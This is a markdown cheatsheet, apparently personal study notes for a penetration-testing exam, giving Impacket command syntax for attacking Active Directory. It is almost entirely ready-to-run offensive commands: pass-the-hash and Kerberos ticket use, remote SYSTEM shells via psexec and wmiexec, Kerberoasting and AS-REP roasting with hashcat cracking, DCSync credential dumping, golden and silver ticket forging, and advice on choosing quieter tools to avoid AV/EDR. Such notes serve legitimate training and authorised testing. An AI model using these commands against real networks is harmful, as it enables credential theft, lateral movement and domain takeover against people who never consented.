---
aliases:
  - impacket
---
# Impacket — Command Cheatsheet

Related: [[0.7 cred_harvesting]] · [[0.8 lateral_movement]] · [[netexec]]

Pure syntax reference for the Impacket tools you reach for in AD. Prose and theory live in [[05-POST-EXPLOITATION/index]] (09 — Active Directory); this is for exam-time lookup.

> Tools may be installed as `tool.py` (e.g. `smbclient.py`) or `impacket-tool` (e.g. `impacket-smbclient`) depending on the box. Both are shown where it matters.

---

## Three Ways to Authenticate

Almost every Impacket tool takes credentials in one of these three forms:

```bash
# 1. Password
<domain>/<user>:'<password>'@<target>

# 2. NT hash (Pass-the-Hash) — LM:NT, LM is the empty aad3b4... value
<domain>/<user>@<target> -hashes aad3b435b51404eeaad3b435b51404ee:<NT-hash>
# shorthand, empty LM: -hashes :<NT-hash>

# 3. Kerberos ticket (ccache) — set KRB5CCNAME first, then:
<domain>/<user>@<HOSTNAME> -k -no-pass -dc-ip <dc-ip>
```

> **Kerberos rule:** use the **hostname**, never the IP (`-k` relies on the SPN/DNS name). Add the host to `/etc/hosts` and pass `-dc-ip` so it can find the KDC.

---

## smbclient.py — Access SMB Shares (grab flags)

```bash
# Password
smbclient.py <domain>/<user>:'<password>'@<target-ip>

# Pass-the-Hash
smbclient.py <domain>/<user>@<target-ip> -hashes :<NT-hash>

# Kerberos ticket
export KRB5CCNAME=<user>.ccache
smbclient.py <domain>/<user>@<HOSTNAME> -k -no-pass -dc-ip <dc-ip>
```

```
# Inside the smbclient.py shell:
shares                 # list available shares
use SHARE1             # connect to a share
ls                     # list files
get flag.txt           # download a file
put payload.exe        # upload a file
cd folder              # change directory
exit
```

---

## Kerberos Ticket Workflow

```bash
# 0. DNS: Kerberos needs the hostname → add it to /etc/hosts
echo '192.168.11.51 SERVER1.thm.loc' >> /etc/hosts

# 1. Request a TGT with a password → writes <user>.ccache
getTGT.py <domain>/<user>:'<password>' -dc-ip <dc-ip>

#    ...or request a TGT with a hash (overpass-the-hash):
getTGT.py <domain>/<user> -hashes :<NT-hash> -dc-ip <dc-ip>

# 2. Point tools at the ticket
export KRB5CCNAME=<user>.ccache
klist                                  # confirm the ticket is loaded

# 3. Use it with any -k -no-pass tool
smbclient.py <domain>/<user>@<HOSTNAME> -k -no-pass -dc-ip <dc-ip>
psexec.py   <domain>/<user>@<HOSTNAME> -k -no-pass -dc-ip <dc-ip>
```

Default ccache location if not exported: `/tmp/krb5cc_<uid>`.

---

## Getting a Shell (Remote Command Execution)

```bash
# SYSTEM shell, noisy (drops a service)
psexec.py  <domain>/<user>:'<password>'@<target>
psexec.py  <domain>/<user>@<target> -hashes :<NT-hash>        # PtH

# Quieter, via WMI
wmiexec.py <domain>/<user>:'<password>'@<target>
wmiexec.py <domain>/<user>@<target> -hashes :<NT-hash>        # PtH

# Via SMB
smbexec.py <domain>/<user>:'<password>'@<target>

# Scheduled-task exec (alternative when others are blocked)
atexec.py  <domain>/<user>:'<password>'@<target> "whoami"
```

---

## Credential Attacks

```bash
# ── Kerberoasting ── request STs for all SPN accounts, output crackable hashes
GetUserSPNs.py <domain>/<user>:'<password>' -dc-ip <dc-ip> -request -outputfile spn.hashes
hashcat -m 13100 spn.hashes /usr/share/wordlists/rockyou.txt

# ── AS-REP Roasting ── find/roast pre-auth-disabled accounts
GetNPUsers.py <domain>/ -usersfile users.txt -dc-ip <dc-ip> -no-pass -outputfile asrep.hashes
GetNPUsers.py <domain>/<user>:'<password>' -dc-ip <dc-ip> -request   # with creds, finds them for you
hashcat -m 18200 asrep.hashes /usr/share/wordlists/rockyou.txt

# ── DCSync ── dump every hash from the DC (needs replication rights)
secretsdump.py -just-dc <domain>/<user>:'<password>'@<dc-ip>
secretsdump.py <domain>/<user>:'<password>'@<target>                 # local SAM+LSA of one host
secretsdump.py <domain>/<user>@<target> -hashes :<NT-hash>           # via PtH
```

---

## Ticket Forging

```bash
# ── Golden Ticket ── needs krbtgt NT hash + domain SID
ticketer.py -nthash <krbtgt-hash> -domain-sid <domain-sid> -domain <domain> Administrator
export KRB5CCNAME=Administrator.ccache
smbclient.py <domain>/Administrator@<HOSTNAME> -k -no-pass -dc-ip <dc-ip>

# ── Silver Ticket ── needs the SERVICE account hash + SPN (no DC contact)
ticketer.py -nthash <service-hash> -domain-sid <domain-sid> -domain <domain> \
  -spn cifs/<HOSTNAME> Administrator

# ── Overpass-the-Hash ── NT hash → Kerberos TGT
getTGT.py <domain>/<user> -hashes :<NT-hash> -dc-ip <dc-ip>
```

---

## RID Cycling & Lookups

```bash
# Resolve usernames from SIDs over a null/authenticated session
lookupsid.py <domain>/<user>:'<password>'@<dc-ip>
lookupsid.py <domain>/'guest':''@<dc-ip>                  # try null/guest
```

---

## Hashcat Modes (quick ref)

|Source|Mode|
|---|---|
|Stored NT hash (from secretsdump/mimikatz)|`1000`|
|NetNTLMv2 (captured by Responder)|`5600`|
|Kerberoast TGS (`$krb5tgs$23$`)|`13100`|
|AS-REP (`$krb5asrep$23$`)|`18200`|

---

## Tips

- **`:<NT-hash>`** — the leading colon means "empty LM hash". You almost never need the LM half.
- **Password has special characters?** Single-quote it: `'P@ss!word'`. For `@` inside a password, use the `-hashes` form or URL-encode.
- **`-dc-ip` matters for Kerberos** — your attacker box usually can't resolve the domain's DNS, so tell the tool where the KDC is.
- **`psexec` = SYSTEM but loud; `wmiexec` = quieter**. If AV/EDR is a worry, prefer `wmiexec`/`atexec`.
- See [[05-POST-EXPLOITATION/index]] for the full AD attack chain and [[hashcat]] for cracking detail.